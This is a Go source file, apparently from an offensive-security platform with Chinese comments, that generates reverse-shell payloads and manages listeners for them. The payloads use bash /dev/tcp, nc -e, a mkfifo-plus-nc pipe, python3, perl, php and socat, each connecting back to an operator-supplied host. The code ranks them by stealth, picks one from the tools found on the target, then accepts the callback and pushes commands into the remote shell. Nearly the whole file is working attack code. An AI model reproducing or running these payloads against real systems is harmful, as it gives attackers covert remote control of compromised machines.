package server

import (
	"crypto/rand"
	"encoding/hex"
	"errors"
	"fmt"
	"net"
	"strconv"
	"strings"
	"sync"
	"time"
)

// 反弹 shell：平台侧起监听器，目标侧执行载荷回连。
//
// 与 webshell/内网会话的区别：这条链路不依赖目标上已有的落脚点是否存活——
// 载荷一旦执行，连接由目标主动发起，目标重启或换 IP 都不影响已建立的会话。
// 代价是必须有一个目标可达的平台监听端口，且落地物（监听器本身）要登记进
// 台账，撤离时统一关闭。

// ReverseShellKind 描述载荷使用的目标侧能力。选型顺序由 reverseShellKinds 决定：
// 越靠前越「安静」（不落文件、不依赖解释器），越靠后越通用但特征越明显。
type ReverseShellKind string

const (
	// ReverseShellBashDevTCP 用 bash 内建的 /dev/tcp，最隐蔽，但要求 bash 编译时
	// 开启了 net redirections（Debian/Ubuntu 默认开，Alpine 的 busybox ash 不支持）。
	ReverseShellBashDevTCP ReverseShellKind = "bash_devtcp"
	// ReverseShellNcE 用 `nc -e /bin/sh`，GNU netcat 与 busybox 都支持 -e。
	ReverseShellNcE ReverseShellKind = "nc_e"
	// ReverseShellNcFifo 用 mkfifo + 两条 nc，兼容没有 -e 的 netcat 变体（如 ncat）。
	ReverseShellNcFifo ReverseShellKind = "nc_fifo"
	// ReverseShellPython3 用 python3 socket，跨平台且稳定。
	ReverseShellPython3 ReverseShellKind = "python3"
	// ReverseShellPerl 用 perl socket，perl 在老系统上比 python 更常见。
	ReverseShellPerl ReverseShellKind = "perl"
	// ReverseShellPHP 用 php socket，目标已有 webshell 时最省事（不需要额外解释器）。
	ReverseShellPHP ReverseShellKind = "php"
	// ReverseShellSocat 用 socat 拿完整 PTY，交互体验最好。
	ReverseShellSocat ReverseShellKind = "socat"
)

// reverseShellKinds 是自动选型的优先级：先看目标有什么，再从最隐蔽的往下退。
var reverseShellKinds = []ReverseShellKind{
	ReverseShellSocat,
	ReverseShellBashDevTCP,
	ReverseShellPython3,
	ReverseShellPerl,
	ReverseShellNcE,
	ReverseShellNcFifo,
	ReverseShellPHP,
}

// ReverseShellPayload 是一次投递的完整产物。
type ReverseShellPayload struct {
	Kind    ReverseShellKind `json:"kind"`
	Command string           `json:"command"`
	// Why 记录选型理由，便于审计时回答「为什么用了这个载荷」。
	Why string `json:"why"`
}

// reverseShellHostPort 校验回连地址。地址来自操作者输入，拼进 shell 命令前
// 必须确认它不会被 shell 解释成别的东西。
func reverseShellHostPort(host string, port int) (string, string, error) {
	h := strings.TrimSpace(host)
	if h == "" {
		return "", "", errors.New("回连地址不能为空")
	}
	if port <= 0 || port > 65535 {
		return "", "", errors.New("回连端口必须在 1-65535 之间")
	}
	// 只接受 IP 或普通主机名：字母、数字、点、连字符、冒号（IPv6）。
	for _, r := range h {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9':
		case r == '.' || r == '-' || r == ':' || r == '_':
		default:
			return "", "", fmt.Errorf("回连地址含非法字符 %q，只允许字母/数字/点/连字符/冒号", r)
		}
	}
	// IPv6 字面量在 shell 里要加方括号，否则 nc/socat 会把它拆成多段。
	if strings.Contains(h, ":") && !strings.HasPrefix(h, "[") {
		h = "[" + h + "]"
	}
	return h, strconv.Itoa(port), nil
}

// buildReverseShellCommand 按指定方式拼载荷。全部命令都经 shQuote 处理回连
// 地址，且不把地址直接拼在可被 shell 二次解释的位置。
func buildReverseShellCommand(kind ReverseShellKind, host string, port int) (string, error) {
	h, p, err := reverseShellHostPort(host, port)
	if err != nil {
		return "", err
	}
	switch kind {
	case ReverseShellBashDevTCP:
		// bash 的 /dev/tcp 不支持主机名带引号，写法固定；地址已校验过字符集。
		return fmt.Sprintf("bash -c 'exec bash -i &>/dev/tcp/%s/%s <&1'", h, p), nil
	case ReverseShellNcE:
		return fmt.Sprintf("rm -f /tmp/.f; nc %s %s -e /bin/sh", h, p), nil
	case ReverseShellNcFifo:
		// 经典 FIFO 双向管道：没有 -e 的 netcat 也能用。
		return fmt.Sprintf("rm -f /tmp/.f; mkfifo /tmp/.f; cat /tmp/.f | /bin/sh -i 2>&1 | nc %s %s >/tmp/.f", h, p), nil
	case ReverseShellPython3:
		script := "import socket,subprocess,os,pty\n" +
			"s=socket.socket()\n" +
			"s.connect((" + strconv.Quote(h) + "," + p + "))\n" +
			"os.dup2(s.fileno(),0)\n" +
			"os.dup2(s.fileno(),1)\n" +
			"os.dup2(s.fileno(),2)\n" +
			"pty.spawn(\"/bin/sh\")\n"
		return "python3 -c " + shQuote(script), nil
	case ReverseShellPerl:
		script := "use Socket;$i=\"" + h + "\";$p=" + p + ";" +
			"socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));" +
			"if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");" +
			"open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}"
		return "perl -e " + shQuote(script), nil
	case ReverseShellPHP:
		script := "$s=fsockopen(" + strconv.Quote(h) + "," + p + ");" +
			"$p=proc_open(\"/bin/sh -i\",array(0=>$s,1=>$s,2=>$s),$x);"
		return "php -r " + shQuote(script), nil
	case ReverseShellSocat:
		// EXEC 带 pty，交互体验最好；stderr 也要重定向，否则提示符会丢。
		return fmt.Sprintf("socat EXEC:'/bin/sh -li',pty,stderr,setsid,sigint,sane TCP:%s:%s", h, p), nil
	}
	return "", errors.New("不支持的反弹 shell 类型: " + string(kind))
}

// selectReverseShellKind 按目标已探测到的工具选型。bins 来自 intranetProbeInfo。
// 返回的 why 说明为什么选它，以及被跳过的候选（审计时要能复盘）。
func selectReverseShellKind(bins []string) (ReverseShellKind, string, bool) {
	has := func(names ...string) bool {
		for _, b := range bins {
			for _, n := range names {
				if b == n {
					return true
				}
			}
		}
		return false
	}
	switch {
	case has("socat"):
		return ReverseShellSocat, "目标有 socat，用它拿完整 PTY（交互体验最好，stderr/setsid 都齐）", true
	case has("bash"):
		return ReverseShellBashDevTCP, "目标有 bash，用内建 /dev/tcp 回连（不落文件、不起额外进程，最隐蔽）", true
	case has("python3"):
		return ReverseShellPython3, "目标没有 socat/bash，用 python3 socket 回连（跨平台稳定）", true
	case has("perl"):
		return ReverseShellPerl, "目标没有 socat/bash/python3，用 perl socket 回连", true
	case has("nc"), has("ncat"):
		return ReverseShellNcE, "目标只有 nc，用 nc -e /bin/sh 回连", true
	case has("busybox"):
		return ReverseShellNcFifo, "目标只有 busybox，用 mkfifo + nc 管道回连（busybox nc 不一定有 -e）", true
	case has("php"):
		return ReverseShellPHP, "目标只有 php，用 php -r fsockopen 回连（已有 webshell 时最省事）", true
	}
	return "", "目标上没有 socat/bash/python3/perl/nc/busybox/php，无法自动生成反弹 shell 载荷", false
}

// ReverseShellListener 是一个平台侧监听器：接受目标回连，把 socket 交给会话。
type ReverseShellListener struct {
	ID        int64     `json:"id"`
	Host      string    `json:"host"`
	Port      int       `json:"port"`
	Kind      string    `json:"kind"`
	Status    string    `json:"status"`
	CreatedAt time.Time `json:"created_at"`
	// ConnectedAt 是目标实际连上的时间；未连上为 nil。
	ConnectedAt *time.Time `json:"connected_at,omitempty"`
	// Peer 是连上来的目标地址。
	Peer string `json:"peer,omitempty"`

	ln net.Listener
	mu sync.Mutex
	// conn 是当前活动连接。同一监听器只保留一条：新连接进来时旧连接会被顶掉，
	// 避免平台侧堆积一串半死连接。
	conn   net.Conn
	closed bool
}

// reverseShellRegistry 管理本进程内的监听器。监听器是进程态资源，不入库——
// 平台重启后目标上的载荷还在跑，但监听器没了，所以 API 必须明确告知这一点。
type reverseShellRegistry struct {
	mu        sync.Mutex
	nextID    int64
	listeners map[int64]*ReverseShellListener
}

var reverseShells = &reverseShellRegistry{listeners: map[int64]*ReverseShellListener{}}

// startReverseShellListener 起一个监听器并返回它。bindHost 是监听地址
// （通常 0.0.0.0），callbackHost 是告诉目标回连用的地址（通常是平台对外 IP）。
func (r *reverseShellRegistry) start(bindHost string, port int, kind string) (*ReverseShellListener, error) {
	if port <= 0 || port > 65535 {
		return nil, errors.New("监听端口必须在 1-65535 之间")
	}
	ln, err := net.Listen("tcp", net.JoinHostPort(bindHost, strconv.Itoa(port)))
	if err != nil {
		return nil, fmt.Errorf("监听 %s:%d 失败：%w", bindHost, port, err)
	}
	r.mu.Lock()
	r.nextID++
	l := &ReverseShellListener{
		ID: r.nextID, Host: bindHost, Port: port, Kind: kind,
		Status: "listening", CreatedAt: time.Now(), ln: ln,
	}
	r.listeners[l.ID] = l
	r.mu.Unlock()

	go l.acceptLoop()
	return l, nil
}

// acceptLoop 持续接受回连。平台重启或监听器关闭时退出。
func (l *ReverseShellListener) acceptLoop() {
	for {
		conn, err := l.ln.Accept()
		if err != nil {
			l.mu.Lock()
			closed := l.closed
			l.mu.Unlock()
			if closed {
				return
			}
			// 临时的 accept 错误（EMFILE 等）不该让监听器整体退出。
			time.Sleep(100 * time.Millisecond)
			continue
		}
		l.mu.Lock()
		// 顶掉旧连接：同一监听器只保留一条活动会话。
		if l.conn != nil {
			_ = l.conn.Close()
		}
		l.conn = conn
		now := time.Now()
		l.ConnectedAt = &now
		l.Peer = conn.RemoteAddr().String()
		l.Status = "connected"
		l.mu.Unlock()
	}
}

// Write 把命令送进目标 shell。命令必须以换行结尾，否则目标 shell 不会执行。
func (l *ReverseShellListener) Write(cmd string) error {
	l.mu.Lock()
	conn := l.conn
	l.mu.Unlock()
	if conn == nil {
		return errors.New("还没有目标回连")
	}
	if !strings.HasSuffix(cmd, "\n") {
		cmd += "\n"
	}
	_ = conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
	_, err := conn.Write([]byte(cmd))
	return err
}

// ReadNonBlocking 读取当前缓冲区里已有的输出，不等待。
// 反弹 shell 没有请求-响应边界，只能非阻塞地取「到目前为止攒下的输出」。
func (l *ReverseShellListener) ReadNonBlocking(maxBytes int) ([]byte, error) {
	l.mu.Lock()
	conn := l.conn
	l.mu.Unlock()
	if conn == nil {
		return nil, errors.New("还没有目标回连")
	}
	if maxBytes <= 0 || maxBytes > 1<<20 {
		maxBytes = 65536
	}
	buf := make([]byte, maxBytes)
	_ = conn.SetReadDeadline(time.Now().Add(200 * time.Millisecond))
	n, err := conn.Read(buf)
	if n > 0 {
		return buf[:n], nil
	}
	if err != nil {
		// 超时是正常情况：只是暂时没有输出。
		var ne net.Error
		if errors.As(err, &ne) && ne.Timeout() {
			return nil, nil
		}
		return nil, err
	}
	return nil, nil
}

// Close 关掉监听器和当前连接。
func (l *ReverseShellListener) Close() error {
	l.mu.Lock()
	if l.closed {
		l.mu.Unlock()
		return nil
	}
	l.closed = true
	l.Status = "closed"
	conn := l.conn
	l.conn = nil
	ln := l.ln
	l.mu.Unlock()

	if conn != nil {
		_ = conn.Close()
	}
	if ln != nil {
		return ln.Close()
	}
	return nil
}

// snapshot 返回不含内部锁与连接的副本，供 API 序列化。
// 必须逐字段构造：ReverseShellListener 内含 sync.Mutex，直接解引用拷贝会把锁
// 一并复制走（go vet 会报 assignment copies lock value），而且副本上的锁与原
// 对象不是同一把，起不到保护作用。
func (l *ReverseShellListener) snapshot() ReverseShellListener {
	l.mu.Lock()
	defer l.mu.Unlock()
	return ReverseShellListener{
		ID:          l.ID,
		Host:        l.Host,
		Port:        l.Port,
		Kind:        l.Kind,
		Status:      l.Status,
		CreatedAt:   l.CreatedAt,
		ConnectedAt: l.ConnectedAt,
		Peer:        l.Peer,
	}
}

func (r *reverseShellRegistry) get(id int64) (*ReverseShellListener, bool) {
	r.mu.Lock()
	defer r.mu.Unlock()
	l, ok := r.listeners[id]
	return l, ok
}

func (r *reverseShellRegistry) list() []ReverseShellListener {
	r.mu.Lock()
	defer r.mu.Unlock()
	out := make([]ReverseShellListener, 0, len(r.listeners))
	for _, l := range r.listeners {
		out = append(out, l.snapshot())
	}
	return out
}

func (r *reverseShellRegistry) remove(id int64) bool {
	r.mu.Lock()
	l, ok := r.listeners[id]
	if ok {
		delete(r.listeners, id)
	}
	r.mu.Unlock()
	if ok {
		_ = l.Close()
	}
	return ok
}

// reverseShellToken 生成一个短随机标记，用于区分同一主机上的多次投递。
func reverseShellToken() string {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return "jw"
	}
	return hex.EncodeToString(b)
}
